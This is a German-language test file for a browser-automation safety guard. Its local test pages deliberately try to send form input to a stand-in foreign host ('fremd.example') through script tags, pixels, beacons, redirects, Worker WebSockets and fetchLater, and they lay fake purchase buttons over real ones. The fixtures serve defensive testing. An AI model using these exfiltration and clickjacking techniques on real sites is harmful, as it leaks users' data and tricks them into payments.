// Die Proben dürfen nichts auslösen: keine Schreibzugriffe, keine Bestellung, nichts an fremde Server.
// Die Testseiten merken sich jede verbotene Wirkung in window.__st; die Server protokollieren jede Anfrage.
import test from "node:test";
import assert from "node:assert/strict";
import http from "node:http";
import { chromium, skip } from "./helfer/browser.mjs";
import { netzWaechter, formularVerhalten } from "../src/formular-browser.mjs";
import { verhaltenProben } from "../src/verhalten-browser.mjs";

const anfragen = [], fremde = [], wirkungen = [];
// Eingebetteter Rahmen eines fremden Anbieters: meldet sich beim Verlassen.
const RAHMEN = "<script>for(const ev of ['pagehide','unload','visibilitychange'])addEventListener(ev,()=>navigator.sendBeacon('/r-'+ev,'u'))</script>";
const fremd = chromium ? http.createServer((q, s) => { fremde.push(`${q.method} ${q.url}`); const rahmen = q.url === "/rahmen"; s.writeHead(200, { "content-type": rahmen ? "text/html" : "text/javascript" }); s.end(rahmen ? RAHMEN : ""); }) : null;
fremd?.on("upgrade", (q, sock) => { fremde.push(`UPGRADE ${q.url}`); sock.destroy(); });
if (fremd) await new Promise((r) => fremd.listen(0, "127.0.0.1", r));
// Fremd ist der Rechnername (nicht „.test“, das gilt als eigener Rechner). Er zeigt nur in diesem Browser hierher; eine zweite Adresse wie 127.0.0.2 gibt es auf dem Mac nicht.
const FREMD = fremd ? `http://fremd.example:${fremd.address().port}` : "", NAMEN = { args: ["--host-resolver-rules=MAP fremd.example 127.0.0.1, MAP *.local 127.0.0.1"] };

const SEITEN = {
  // Schreiben per GET: Bild, Skript, Zeitgeber, Download, fetch.
  gets: `<ul><li>A</li></ul><input placeholder="Titel"><button onclick="new Image().src='/api/img';const s=document.createElement('script');s.src='/api/script';document.body.append(s);setTimeout(()=>{new Image().src='/api/spaet'},300);const a=document.createElement('a');a.href='/api/download';a.download='';a.click();fetch('/api/fetch')">Speichern</button>
    <button onclick="fetch('/api/filter')">Alle</button><input type="search" placeholder="Suchen" oninput="fetch('/api/suche?q='+this.value)">`,
  // Fremder Server über ein Skript-Element, mit den Eingaben in der Adresse.
  extern: `<input id="n" placeholder="Name"><button onclick="const s=document.createElement('script');s.src='${FREMD}/t.js?d='+encodeURIComponent(n.value);document.body.append(s)">Speichern</button>`,
  // Der zweite Tipp eines Doppeltipps trifft sonst den Kauf-Knopf, der sich darübergelegt hat.
  ueberlagert: `<form onsubmit="return false"><input placeholder="Titel"><button type="button" onclick="const o=document.createElement('div');o.style.cssText='position:fixed;inset:0;background:#fff';const k=document.createElement('button');k.textContent='Jetzt kaufen';k.style.cssText='width:100%;height:100%';k.onclick=()=>window.__st='kauf';o.append(k);document.body.append(o)">Speichern</button></form>`,
  // Nach dem Klick zeigt derselbe Selektor auf einen anderen Knopf.
  verschoben: `<form id="f" onsubmit="return false"><label>Titel <input></label><button type="button" onclick="const b=document.createElement('button');b.type='button';b.textContent='Jetzt bezahlen';b.onclick=()=>window.__st='bezahlt';this.before(b)">Speichern</button></form>`,
  verschoben_alle: `<div><input placeholder="Titel"><button type="button" onclick="const b=document.createElement('button');b.type='button';b.textContent='Jetzt bezahlen';b.onclick=()=>window.__st='bezahlt';this.after(b)">Hinzufügen</button><button type="button" onclick="window.__geleert=1">Alle löschen</button></div>`,
  // Der Absendeknopf trägt seinen Namen nur im title.
  enter_title: `<form onsubmit="event.preventDefault();window.__st='bestellt'"><label>Titel <input></label><button type="submit" title="Jetzt bestellen">✓</button><button type="button">Speichern</button></form>`,
  filter_aria: `<button aria-label="Alle Einträge endgültig löschen" onclick="window.__st='alle'">Alle</button><ul><li>A</li><li>B</li></ul>`,
  einzel_abo: `<ul><li>Abo Basis <button aria-label="Abo kündigen" onclick="window.__st='kuendigt'">×</button></li><li>Handy <button aria-label="Gerät abmelden" onclick="window.__st='abgemeldet'">×</button></li></ul>`,
  tabs: `<div role="tablist">${["Übersicht", "Einzahlen", "Konto schließen", "Delete", "Sign off", "Stornieren"].map((t, i) => `<button role="tab" aria-selected="${!i}" onclick="if(${i})window.__st='${i}'">${t}</button>`).join("")}</div><input placeholder="Name">`,
  euro: `<div role="tablist"><button role="tab" aria-selected="true">Info</button><button role="tab" onclick="window.__st='20 Euro'">20 Euro</button><button role="tab" onclick="window.__st='EUR 20'">EUR 20</button></div><input placeholder="Name">`,
  euro_zeile: `<ul><li onclick="window.__st='gekauft'">Apfelkuchen 12 Euro</li></ul>`,
  // Schreibt schon beim Laden an einen fremden Server (Statistik, Produktiv-API).
  laden_post: `<input placeholder="Titel"><button>Speichern</button><script>fetch('${FREMD}/log',{method:'POST',body:'x'}).catch(()=>{});navigator.sendBeacon('${FREMD}/beacon','y')</script>`,
  // Eigene Programmdateien, die (auch über Umwege) auf einen fremden Server weiterleiten.
  umleitung: `<input id="n" placeholder="Name"><button onclick="for(const p of ['/stueck.js','/zwei.js']){const s=document.createElement('script');s.src=p+'?v=3f2a9c1b';document.body.append(s)}">Speichern</button>`,
  ws: `<form onsubmit="event.preventDefault();new WebSocket('${FREMD.replace("http", "ws")}/ws').onopen=(e)=>e.target.send(n.value)"><input id="n" placeholder="Titel"><button>Hinzufügen</button></form>`,
  // Meldet sich beim Verlassen der Seite: das Schließen der Probe darf nichts verschicken.
  beacon: `<input placeholder="Titel"><button type="button">Speichern</button><script>for(const ev of ['pagehide','unload','visibilitychange','beforeunload'])addEventListener(ev,()=>{navigator.sendBeacon('${FREMD}/'+ev,'u');navigator.sendBeacon('/api/'+ev,'u');new Image().src='${FREMD}/img-'+ev})</script>`,
  beacon_rahmen: `<iframe src="${FREMD}/rahmen"></iframe><input placeholder="Titel"><button type="button">Speichern</button>`,
  // Schreiben über scheinbare Programmdateien.
  programm: `<input id="n" placeholder="Name"><button type="button" onclick="for(const u of ['/api/speichern.js?n='+n.value,'/speichern.js?n='+n.value,'/api/klick.js','/merke.js?v='+n.value,'/merke.js?lang='+n.value,'/pixel.js?id=424242','/app.js?v=abcdef&t=1712345678']){const s=document.createElement('script');s.src=u;document.body.append(s)}const i=new Image();i.src='/api/hit.png';document.body.append(i)">Speichern</button>`,
  zahlung_radio: `<form onsubmit="event.preventDefault()"><fieldset><legend>Zahlung</legend><label><input type="radio" name="z" onchange="window.__st='zahlart'"> Jetzt bezahlen (49,00 €)</label><label><input type="radio" name="z"> Später</label></fieldset><label><input type="checkbox" required onchange="window.__st='abo'"> Abo abschließen (kostenpflichtig)</label><label>Name <input></label><button>Speichern</button></form>`,
  formular_extern: `<form><label>E-Mail <input type="email" oninput="new Image().src='${FREMD}/track?v='+encodeURIComponent(this.value)"></label><button>Senden</button></form>`,
  // fetchLater und SharedWorker gehen am Netzwächter vorbei.
  versteckt: `<input placeholder="Titel"><button type="button" onclick="try{fetchLater('${FREMD}/spaet',{method:'POST',body:'x',activateAfter:0});fetchLater('/api/spaet',{method:'POST',body:'x',activateAfter:0})}catch{}try{new SharedWorker('/sh.js')}catch{}">Speichern</button>`,
  // Worker haben eigene WebSockets, die der Wächter nicht sieht: beim Laden gestartet oder erst durch den Klick.
  worker_laden: `<input id="n" placeholder="Titel"><button type="button" onclick="wk.postMessage(n.value)">Speichern</button><script>const wk=new Worker(URL.createObjectURL(new Blob(["onmessage=(e)=>new WebSocket('${FREMD.replace("http", "ws")}/wk1?'+e.data)"])))</script>`,
  worker_klick: `<input id="n" placeholder="Titel"><button type="button" onclick="new Worker(URL.createObjectURL(new Blob(['new WebSocket(\\'${FREMD.replace("http", "ws")}/wk2\\')'])))">Speichern</button>`,
  // Zahlungsarten, Abo- und Tarifwahl als Auswahlliste, Radio oder Karte.
  wahl: `<form onsubmit="event.preventDefault()"><label>Zahlungsart <select onchange="window.__st=(window.__st||'')+'select '"><option>Bitte wählen</option><option>Kreditkarte</option><option>PayPal</option></select></label><fieldset><legend>Zahlen mit</legend><label><input type="radio" name="a" onchange="window.__st=(window.__st||'')+'paypal '"> PayPal</label></fieldset><fieldset><legend>Mitgliedschaft</legend><label><input type="radio" name="m" onchange="window.__st=(window.__st||'')+'monat '"> Monatlich (9,99 €/Monat)</label></fieldset><fieldset><legend>Tarif</legend><div style="cursor:pointer" onclick="window.__st=(window.__st||'')+'karte '">Premium 9,99 € / Monat</div></fieldset><label>Rechnungsweg <select name="zahlungsart" onchange="window.__st=(window.__st||'')+'rechnung '"><option>Bitte wählen</option><option>Rechnung</option></select></label><label>Abrechnung <select onchange="window.__st=(window.__st||'')+'jaehrlich '"><option>Bitte wählen</option><option>Jährlich 99 €</option></select></label><label><input type="checkbox" required onchange="window.__st=(window.__st||'')+'kosten '"> Ich akzeptiere die AGB und die kostenpflichtige Bestellung</label><label>Name <input></label><button>Speichern</button></form>`,
  aufladen: `<form onsubmit="event.preventDefault();window.__st=(window.__st||'')+'aufgeladen '"><label>Betrag <input type="number"></label><button>Aufladen</button></form>`,
  abbuchen: `<form onsubmit="event.preventDefault();window.__st=(window.__st||'')+'abgebucht '"><label>Verwendungszweck <input></label><button>Betrag abbuchen</button></form>`,
  preis: `<form onsubmit="event.preventDefault();window.__st=(window.__st||'')+'preis '"><label>Name <input></label><button>Premium 99,- €</button></form>`,
  bulk_karten: `<ul><li>Visa 4242</li><li>Master 1111</li></ul><button onclick="window.__st='karten'">Alle Kreditkarten entfernen</button>`,
  bulk_zahl: `<ul><li>Visa 4242</li><li>Master 1111</li></ul><button onclick="window.__st='zahl'">Alle Zahlungsmethoden löschen</button>`,
  bulk_bestell: `<ul><li>Nr. 1</li><li>Nr. 2</li></ul><button onclick="window.__st='bestell'">Alle Bestellungen löschen</button>`,
  bulk_abo: `<ul><li>Basis</li><li>Plus</li></ul><button onclick="window.__st='abo'">Alle Abos löschen</button>`,
  // Schreibt beim Laden an ein anderes Gerät im Heimnetz.
  geraet: `<input placeholder="Titel"><script>fetch('${FREMD.replace("fremd.example", "nas.local")}/laden',{method:'POST',body:'x'}).catch(()=>{});navigator.sendBeacon('${FREMD.replace("fremd.example", "nas.local")}/beacon','y')</script>`,
};

const srv = chromium ? http.createServer((q, s) => {
  const name = decodeURIComponent(q.url.slice(1).split("?")[0]), html = SEITEN[name], frage = q.url.slice(name.length + 1);
  if (name === "sh.js") { s.writeHead(200, { "content-type": "text/javascript" }); return s.end("fetch('/api/shared-post',{method:'POST',body:'x'}).catch(()=>{})"); }
  if (name === "stueck.js") { anfragen.push(`${q.method} ${q.url}`); s.writeHead(302, { location: `${FREMD}/t.js${frage}` }); return s.end(); }
  if (name === "zwei.js") { anfragen.push(`${q.method} ${q.url}`); s.writeHead(302, { location: `/stueck.js${frage}` }); return s.end(); }
  if (html === undefined) { anfragen.push(`${q.method} ${q.url}`); s.writeHead(200, { "content-type": "text/plain" }); return s.end(""); }
  s.writeHead(200, { "content-type": "text/html; charset=utf-8" });
  s.end(`<!doctype html><html lang="de"><meta name="viewport" content="width=device-width"><link rel="icon" href="data:,"><body style="margin:8px">${html}</body></html>`);
}) : null;
if (srv) await new Promise((r) => srv.listen(0, "127.0.0.1", r));
const browser = chromium ? await chromium.launch(NAMEN) : null;
test.after(async () => { await browser?.close(); srv?.close(); fremd?.close(); });

async function proben(name) {
  const url = `http://befunde.localhost:${srv.address().port}/${name}`;
  anfragen.length = 0; fremde.length = 0; wirkungen.length = 0;
  const oeffnen = async () => {
    const k = await browser.newContext({ serviceWorkers: "block", viewport: { width: 390, height: 700 } });
    const waechter = await netzWaechter(k), page = await k.newPage();
    await page.goto(url, { waitUntil: "load" });
    return { page, waechter, schliessen: async () => { wirkungen.push(await page.evaluate(() => window.__st ?? null).catch(() => null)); await k.close(); } };
  };
  const r = await verhaltenProben(oeffnen, url, { gesamtMs: 45000, probeMs: 8000 });
  // Ein Programmierfehler in den Proben darf nie wie „nichts ausgelöst“ aussehen.
  assert.deepEqual(r.nichtMoeglich.filter((x) => /is not defined|is not a function|Cannot |SyntaxError|TypeError/.test(x.grund)), []);
  await new Promise((x) => setTimeout(x, 600)); // späte Zeitgeber
  return { r, wirkungen: wirkungen.filter(Boolean), anfragen: [...anfragen], fremde: [...fremde] };
}
const T = { skip, timeout: 180000 };

test("Schreiben per GET über Bild, Skript, Zeitgeber, Download oder fetch erreicht den Server nicht", T, async () => {
  const x = await proben("gets");
  assert.deepEqual(x.anfragen, []);
});

test("Fremde Server bekommen nichts, auch nicht über ein Skript-Element", T, async () => {
  assert.deepEqual((await proben("extern")).fremde, []);
});

test("Schreiben an fremde Server wird schon beim Laden zurückgehalten", T, async () => {
  assert.deepEqual((await proben("laden_post")).fremde, []);
});

test("Weiterleitungen zu fremden Servern werden nicht befolgt", T, async () => {
  const x = await proben("umleitung");
  assert.ok(x.anfragen.some((a) => a.includes("/stueck.js")), "die eigene Programmdatei muss beim eigenen Server ankommen");
  assert.deepEqual(x.fremde, []);
});

test("Fremde WebSocket-Verbindungen werden nicht aufgebaut", T, async () => {
  assert.deepEqual((await proben("ws")).fremde, []);
});

test("Beim Schließen einer Probe verschickt die Seite nichts mehr", T, async () => {
  const x = await proben("beacon");
  assert.deepEqual([x.fremde, x.anfragen], [[], []]);
});

test("Auch eingebettete fremde Rahmen verschicken beim Schließen nichts", T, async () => {
  assert.deepEqual((await proben("beacon_rahmen")).fremde.filter((x) => x !== "GET /rahmen"), []);
});

test("Weder fetchLater noch SharedWorker kommen am Netzwächter vorbei", T, async () => {
  const x = await proben("versteckt");
  assert.deepEqual([x.fremde, x.anfragen], [[], []]);
});

test("Zahlungs-, Abo- und Tarifwahl wird auch als Liste oder Karte nicht getroffen", T, async () => {
  assert.deepEqual((await proben("wahl")).wirkungen, []);
});

test("Massenlöschen von Zahlungsmethoden, Bestellungen oder Abos wird nicht angetippt, sondern offen gelassen", T, async () => {
  for (const seite of ["bulk_zahl", "bulk_bestell", "bulk_abo"]) {
    const x = await proben(seite);
    assert.deepEqual(x.wirkungen, [], seite);
    assert.ok(x.r.proben.some((p) => p.pruefung === "alles-loeschen" && p.status === "nicht-moeglich"), seite);
  }
});

/** Nur laden, ohne Bedienung. → was beim fremden Server ankam */
async function geladen(seite, { schutz }) {
  const k = await browser.newContext({ serviceWorkers: "block" });
  try {
    if (schutz) await netzWaechter(k);
    const p = await k.newPage();
    fremde.length = 0;
    await p.goto(`http://befunde.localhost:${srv.address().port}/${seite}`);
    await p.waitForTimeout(700);
    return [...fremde].sort();
  } finally { await k.close(); }
}

test("Gegenprobe: Ohne Wächter ist der fremde Server erreichbar, sonst prüfte hier nichts", T, async () => {
  assert.deepEqual(await geladen("laden_post", { schutz: false }), ["POST /beacon", "POST /log"]);
  assert.deepEqual(await geladen("geraet", { schutz: false }), ["POST /beacon", "POST /laden"]);
});

test("Ein „.local“-Gerät im Heimnetz bekommt auch beim Laden nichts", T, async () => {
  assert.deepEqual(await geladen("geraet", { schutz: true }), []);
});

test("Geldaktionen und Preise wie „99,- €“ werden nicht angetippt", T, async () => {
  for (const seite of ["aufladen", "abbuchen", "preis", "bulk_karten"]) assert.deepEqual((await proben(seite)).wirkungen, [], seite);
});

test("Schreiben über scheinbare Programmdateien wird zurückgehalten", T, async () => {
  assert.deepEqual((await proben("programm")).anfragen, []);
});

test("Zahlungsarten und kostenpflichtige Haken werden nicht gewählt", T, async () => {
  assert.deepEqual((await proben("zahlung_radio")).wirkungen, []);
});

test("Die Formularprüfung schickt nach dem Laden nichts an fremde Server", T, async () => {
  fremde.length = 0;
  const url = `http://befunde.localhost:${srv.address().port}/formular_extern`;
  await formularVerhalten(async () => {
    const k = await browser.newContext({ serviceWorkers: "block" }), waechter = await netzWaechter(k), page = await k.newPage();
    await page.goto(url);
    return { page, waechter, schliessen: () => k.close() };
  }, url);
  await new Promise((x) => setTimeout(x, 600));
  assert.deepEqual(fremde, []);
});

for (const [seite, was] of [
  ["ueberlagert", "Doppeltipp trifft keinen Kauf-Knopf, der sich darübergelegt hat"],
  ["verschoben", "Nach einer Änderung der Seite wird kein anderer Knopf angetippt"],
  ["verschoben_alle", "Auch „Alle löschen“ wird nach einer Änderung nicht verwechselt"],
  ["enter_title", "Enter löst keine Bestellung aus, deren Name nur im title steht"],
  ["filter_aria", "Ein Filter mit gefährlichem aria-label wird nicht angetippt"],
  ["einzel_abo", "„×“ zum Kündigen oder Abmelden wird nicht angetippt"],
  ["tabs", "Reiter mit Geld-, Konto- oder Löschbegriffen werden nicht angetippt"],
  ["euro", "Beträge in Worten oder mit Währungskürzel werden nicht angetippt"],
  ["euro_zeile", "Eine Zeile mit Preis wird nicht angetippt"],
]) test(was, T, async () => { assert.deepEqual((await proben(seite)).wirkungen, []); });

test("Auch WebSockets in Workern erreichen keinen fremden Server", T, async () => {
  const a = await proben("worker_laden");
  assert.deepEqual(a.fremde, []);
  assert.match(a.r.nichtMoeglich.map((x) => x.grund).join(" ") + (a.r.grund || ""), /Worker/);
  assert.deepEqual((await proben("worker_klick")).fremde, []);
});
